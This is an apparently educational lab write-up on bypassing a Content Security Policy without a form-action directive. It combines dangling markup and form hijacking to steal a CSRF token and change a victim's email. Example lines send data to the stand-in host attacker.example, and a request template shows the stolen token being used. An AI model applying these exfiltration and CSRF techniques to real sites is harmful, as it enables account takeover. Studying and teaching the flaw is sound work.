## Lab Information

- **Type:** Reflected XSS / Dangling Markup
    
- **Attack:** Form Hijacking
    
- **Protection:** Strict Content Security Policy (CSP)
    
- **Goal:**
    
    1. Exfiltrate the victim's CSRF token.
        
    2. Use the token to authorize changing the victim's email.
        
    3. Change the email to:
        
        ```text
        hacker@evil-user.net
        ```
        
- **Victim interaction:** The injected vector must contain:
    
    ```text
    Click
    ```
    

---

# 1. Lab Description

The application uses a strict CSP that prevents the browser from loading subresources from external domains.

The challenge is to bypass this restriction using a **form hijacking / dangling markup attack**.

The final attack flow is:

```text
Reflected input
      ↓
HTML injection
      ↓
Dangling markup
      ↓
Victim clicks "Click"
      ↓
Form submits data to attacker-controlled server
      ↓
CSRF token is exfiltrated
      ↓
Token is used in change-email request
      ↓
Email changed to hacker@evil-user.net
```

---

# 2. Inspect the CSP

After logging in as `wiener`, I updated the email and inspected the response.

I found:

```http
Content-Security-Policy: default-src 'self'; object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none';
```

The important directives are:

```text
default-src 'self'
script-src 'self'
img-src 'self'
style-src 'self'
object-src 'none'
base-uri 'none'
```

---

# 3. Understand What the CSP Blocks

### `default-src 'self'`

Resources are generally restricted to the same origin.

### `script-src 'self'`

External JavaScript is blocked.

For example:

```html
<script src="https://attacker.example/x.js"></script>
```

would be blocked.

### `img-src 'self'`

External images are blocked.

Therefore, a common exfiltration technique such as:

```html
<img src="https://attacker.example/?csrf=TOKEN">
```

cannot be used.

### `style-src 'self'`

External stylesheets are blocked.

### `object-src 'none'`

Plugins and object resources are disabled.

### `base-uri 'none'`

The page cannot use a `<base>` element to change the base URL.

---

# 4. Find the CSP Weakness

The important observation is that the CSP does **not** contain:

```text
form-action
```

This directive controls where forms are allowed to submit.

Therefore, although external resources are restricted:

```text
script → blocked
image  → blocked
CSS    → blocked
```

a form can potentially submit to an external origin because:

```text
form-action → missing
```

This is the key CSP weakness used by the lab.

---

# 5. Why Normal XSS Exfiltration Does Not Work

A normal external JavaScript payload would be blocked:

```html
<script src="https://attacker.example/x.js"></script>
```

because:

```text
script-src 'self'
```

only allows scripts from the same origin.

Likewise:

```html
<img src="https://attacker.example/?csrf=TOKEN">
```

is blocked because:

```text
img-src 'self'
```

Therefore, we need another way to send the CSRF token to our server.

---

# 6. Form Hijacking

Instead of loading an external resource, we make the browser submit a form to our Exploit Server.

Conceptually:

```html
<form action="https://attacker.example/">
    ...
</form>
```

The browser submits the form directly.

The important point is:

```text
CSP blocks external resources
BUT
form-action is not restricted
```

Therefore, form submission can become our exfiltration channel.

---

# 7. Dangling Markup Attack

The challenge is to obtain sensitive information from the page without executing JavaScript.

A **dangling markup attack** abuses incomplete HTML markup.

For example, if attacker-controlled input is reflected before sensitive HTML:

```html
<input value="ATTACKER_INPUT">
```

the attacker can inject markup that causes the browser to interpret the following page content as part of the injected element/attribute.

Conceptually:

```text
Attacker-controlled markup
        ↓
Sensitive page content
        ↓
CSRF token becomes part of submitted data
        ↓
External form destination
```

This allows sensitive data to be exfiltrated without requiring JavaScript execution.

---

# 8. Victim Interaction

The lab requires the injected vector to contain:

```text
Click
```

because the simulated victim must click the injected element.

The attack therefore creates a clickable vector such as:

```html
<button>Click</button>
```

or another suitable clickable element.

The victim interaction becomes:

```text
Victim opens malicious page
        ↓
Injected vector appears
        ↓
Victim clicks "Click"
        ↓
Form submission occurs
```

---

# 9. Exfiltrating the CSRF Token

The objective is to make the victim's browser send the CSRF token to the attacker-controlled Exploit Server.

The token can then appear in the request received by the Exploit Server.

Conceptually:

```text
Victim page
   ↓
CSRF token
   ↓
Hijacked form
   ↓
External form submission
   ↓
Exploit Server
   ↓
CSRF token captured
```

The important difference from normal XSS exfiltration is:

```text
No JavaScript
No external image
No external script
```

Instead:

```text
HTML + form submission
```

is used.

---

# 10. Use the CSRF Token

After obtaining the victim's token, it can be used to authorize a state-changing request.

The target operation is:

```text
Change email
```

with:

```text
email=hacker@evil-user.net
```

Conceptually:

```http
POST /my-account/change-email
```

with:

```text
email=hacker@evil-user.net
csrf=VICTIM_CSRF_TOKEN
```

The valid CSRF token makes the request appear authorized.

---

# 11. Complete Attack Flow

```text
                    CSP
                     │
        ┌────────────┴────────────┐
        │                         │
 External JS blocked        External images blocked
        │                         │
        └────────────┬────────────┘
                     ↓
             form-action missing
                     ↓
              Form Hijacking
                     ↓
             Dangling Markup
                     ↓
             Victim clicks
                "Click"
                     ↓
          CSRF token submitted
                     ↓
             Exploit Server
                     ↓
             Token obtained
                     ↓
       POST change-email request
                     ↓
      email=hacker@evil-user.net
                     ↓
                  Success
```

---

# 12. Key CSP Analysis

When analyzing CSP, don't only look at what is allowed.

Also look for **important missing directives**.

In this lab:

```text
script-src 'self'     → external JS blocked
img-src 'self'        → external images blocked
style-src 'self'      → external CSS blocked
object-src 'none'     → objects blocked
base-uri 'none'       → base manipulation blocked

form-action            → NOT PRESENT
```

The missing `form-action` directive is the important weakness.

A stronger CSP would explicitly restrict form submissions, for example:

```text
form-action 'self'
```

---

# 13. Why This Is Not a Traditional XSS

Although the lab is categorized under reflected XSS, the actual exploitation technique does not depend on executing JavaScript.

The attack uses:

```text
HTML injection
+
Dangling Markup
+
Form Hijacking
+
Missing CSP form-action restriction
```

This is especially important when:

```text
<script> → blocked
<img> → blocked by CSP
external JS → blocked
```

---

# 14. Bug Bounty Takeaways

### When you find a CSP

Check:

```text
default-src
script-src
img-src
connect-src
frame-src
frame-ancestors
form-action
base-uri
```

Don't assume:

```text
default-src 'self'
```

protects every type of browser action.

---

### Missing `form-action`

If you see a strong CSP like:

```text
default-src 'self';
script-src 'self';
img-src 'self';
```

but there is no:

```text
form-action
```

investigate whether an attacker can control:

```html
<form action="https://attacker.example">
```

or an element with a form-related action.

---

### CSP bypass ≠ CSP removal

The goal isn't necessarily to disable CSP.

Instead, find functionality that the policy forgot to restrict.

In this lab:

```text
CSP successfully blocks external resources
              ↓
But does not restrict form submissions
              ↓
Attacker abuses forms
```

---

# Final Notes

## Vulnerability Chain

```text
Reflected HTML Injection
        ↓
Dangling Markup
        ↓
Form Hijacking
        ↓
Missing form-action in CSP
        ↓
CSRF Token Exfiltration
        ↓
CSRF Request
        ↓
Change Email
```

## Most Important Points

- `script-src 'self'` blocks external JavaScript.
    
- `img-src 'self'` blocks common image-based exfiltration.
    
- The missing `form-action` directive is the CSP weakness.
    
- Form submission can still target an external origin.
    
- Dangling markup can capture sensitive reflected/page content without JavaScript.
    
- The stolen CSRF token can authorize the email-change request.
    
- The simulated victim must click a vector labeled **Click**.
    
- Final target:
    
    ```text
    hacker@evil-user.net
    ```